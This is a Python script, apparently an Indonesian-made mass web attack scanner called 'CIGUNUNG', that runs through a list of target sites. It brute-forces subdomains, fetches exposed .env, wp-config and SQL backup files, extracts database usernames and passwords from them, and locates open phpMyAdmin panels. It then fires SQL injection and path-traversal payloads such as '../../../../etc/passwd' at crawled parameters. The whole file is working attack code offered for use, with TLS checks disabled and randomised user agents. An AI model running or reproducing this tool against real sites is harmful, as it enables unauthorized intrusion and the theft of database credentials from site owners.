#!/usr/bin/env python3
# CIGUNUNG v9.9 - FULL GRAY EDITION
# Super Power Full Scanner - Made in Indonesia 2025
# No Mercy | No Delay | All in Terminal

import requests, re, sys, os, random, time, dns.resolver
from urllib.parse import urljoin, urlparse, parse_qs, urlencode
from bs4 import BeautifulSoup
from tqdm import tqdm
from colorama import init, Fore, Style
from fake_useragent import UserAgent
import urllib3, threading, socket

urllib3.disable_warnings()
init(autoreset=True)

ua = UserAgent()
session = requests.Session()
session.verify = False
session.headers.update({'User-Agent': ua.random})

R = Fore.RED + "[CRITICAL] " + Style.RESET_ALL
Y = Fore.YELLOW + "[HIGH] " + Style.RESET_ALL
G = Fore.GREEN + "[INFO] " + Style.RESET_ALL
C = Fore.CYAN
W = Style.RESET_ALL

print(f"""
{R} ██████╗ █████╗  █████╗ ██╗   ██╗███╗   ██╗██╗   ██╗███╗   ██╗ ██████╗
{R}██╔════╝██╔══██╗██╔══██╗██║   ██║████╗  ██║██║   ██║████╗  ██║██╔════╝
{R}██║     ███████║██║  ██║██║   ██║██╔██╗ ██║██║   ██║██╔██╗ ██║██║  ███╗
{R}██║     ██╔══██║██║  ██║██║   ██║██║╚██╗██║██║   ██║██║╚██╗██║██║   ██║
{R}╚██████╗██║  ██║╚█████╔╝╚██████╔╝██║ ╚████║╚██████╔╝██║ ╚████║╚██████╔╝
{R} ╚═════╝╚═╝  ╚═╝ ╚════╝  ╚═════╝ ╚═╝  ╚═══╝ ╚═════╝ ╚═╝  ╚═══╝ ╚═════╝
{Y}                                 FULL GRAY EDITION v9.9 - NO MERCY
{C}                                 Dibuat khusus buat bos yang satu ini
""")

def banner(target):
    print(f"{C}╔{'═'*60}")
    print(f"{C}║ TARGET → {target:<50} {C}║")
    print(f"{C}╚{'═'*60}{W}")

def subdomain_brute(domain):
    wordlist = ["admin", "cpanel", "webmail", "mail", "ftp", "test", "dev", "staging", "api", "db", "backup", "old", "new"]
    found = []
    for word in wordlist:
        sub = f"{word}.{domain}"
        try:
            answers = dns.resolver.resolve(sub, 'A')
            for rdata in answers:
                print(f"{R}SUBDOMAIN FOUND → {sub} [{rdata.address}]")
                found.append(f"http://{sub}")
        except:
            pass
    return found

def check_exposed_files(target):
    files = [
        ".env", "wp-config.php", "wp-config.php.bak", "config.php", "configuration.php",
        ".git/HEAD", "backup.sql", "db_backup.sql", "phpinfo.php", "info.php"
    ]
    for f in files:
        r = session.get(urljoin(target, f), timeout=8)
        if r.status_code == 200:
            if "DB_PASSWORD" in r.text or "APP_KEY" in r.text or "ref: refs/heads" in r.text:
                print(f"{R}EXPOSED → {f}")
                if "DB_PASSWORD" in r.text:
                    db_user = re.search(r"(DB_USER|MYSQL_USER).*?['\"](.*?)['\"]", r.text)
                    db_pass = re.search(r"(DB_PASSWORD|MYSQL_PASS).*?['\"](.*?)['\"]", r.text)
                    if db_user: print(f"{R}   DB_USER: {db_user.group(2)}")
                    if db_pass: print(f"{R}   DB_PASS: {db_pass.group(2)}")
                print(r.text[:600] + "...")

def check_phpmyadmin(target):
    paths = ["phpmyadmin/", "phpMyAdmin/", "pma/", "dbadmin/", "mysql/"]
    for p in paths:
        r = session.get(urljoin(target, p), timeout=8)
        if r.status_code == 200 and "phpMyAdmin" in r.text:
            print(f"{R}PHPMYADMIN TERBUKA → {urljoin(target, p)}")

def sqli_test(url):
    payloads = ["'", "1' OR '1'='1", "1' OR SLEEP(5)-- -"]
    for payload in payloads:
        try:
            r = session.get(url + payload, timeout=10)
            if "syntax" in r.text.lower() or r.elapsed.total_seconds() > 5:
                print(f"{R}SQL INJECTION CONFIRMED → {url + payload}")
                return True
        except:
            pass
    return False

def lfi_test(url):
    payloads = ["../../../../etc/passwd", "../../wp-config.php", "/proc/version"]
    for p in payloads:
        test = url + p
        r = session.get(test, timeout=8)
        if "root:x:" in r.text or "DB_PASSWORD" in r.text:
            print(f"{R}LFI CONFIRMED → {test}")
            return True
    return False

def crawl_params(target):
    r = session.get(target, timeout=10)
    soup = BeautifulSoup(r.text, 'lxml')
    forms = soup.find_all("form")
    params = set()
    for form in forms:
        inputs = form.find_all("input")
        for i in inputs:
            name = i.get("name")
            if name: params.add(name)
    links = soup.find_all("a", href=True)
    for a in links:
        parsed = urlparse(a['href'])
        if parsed.query:
            qs = parse_qs(parsed.query)
            for k in qs.keys():
                params.add(k)
    return list(params)

def main(target):
    target = target.strip().rstrip("/")
    if not target.startswith("http"):
        target = "http://" + target

    banner(target)

    # Subdomain brute
    domain = urlparse(target).netloc
    subdomain_brute(domain)

    # Exposed files
    check_exposed_files(target)

    # phpMyAdmin
    check_phpmyadmin(target)

    # Crawl & test parameters
    try:
        params = crawl_params(target)
        for param in params[:10]:
            test_url = f"{target}?{param}=1"
            sqli_test(test_url)
            lfi_test(test_url)
    except:
        pass

    print(f"{G}Scan selesai untuk {target}\n")

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(f"{Y}Usage: python3 cigunung.py target.txt{W}")
        sys.exit()

    targets = open(sys.argv[1], "r", encoding="utf-8").readlines()
    for t in tqdm(targets, desc=f"{C}CIGUNUNG NYANYI GILA{W}"):
        try:
            main(t)
            time.sleep(0.1)  # ganti 0 buat full no delay
        except:
            continue

    print(f"\n{R}CIGUNUNG SELESAI. SEMUA CELAH UDAH MUNCRAT DI LAYAR, BOS!{W}")
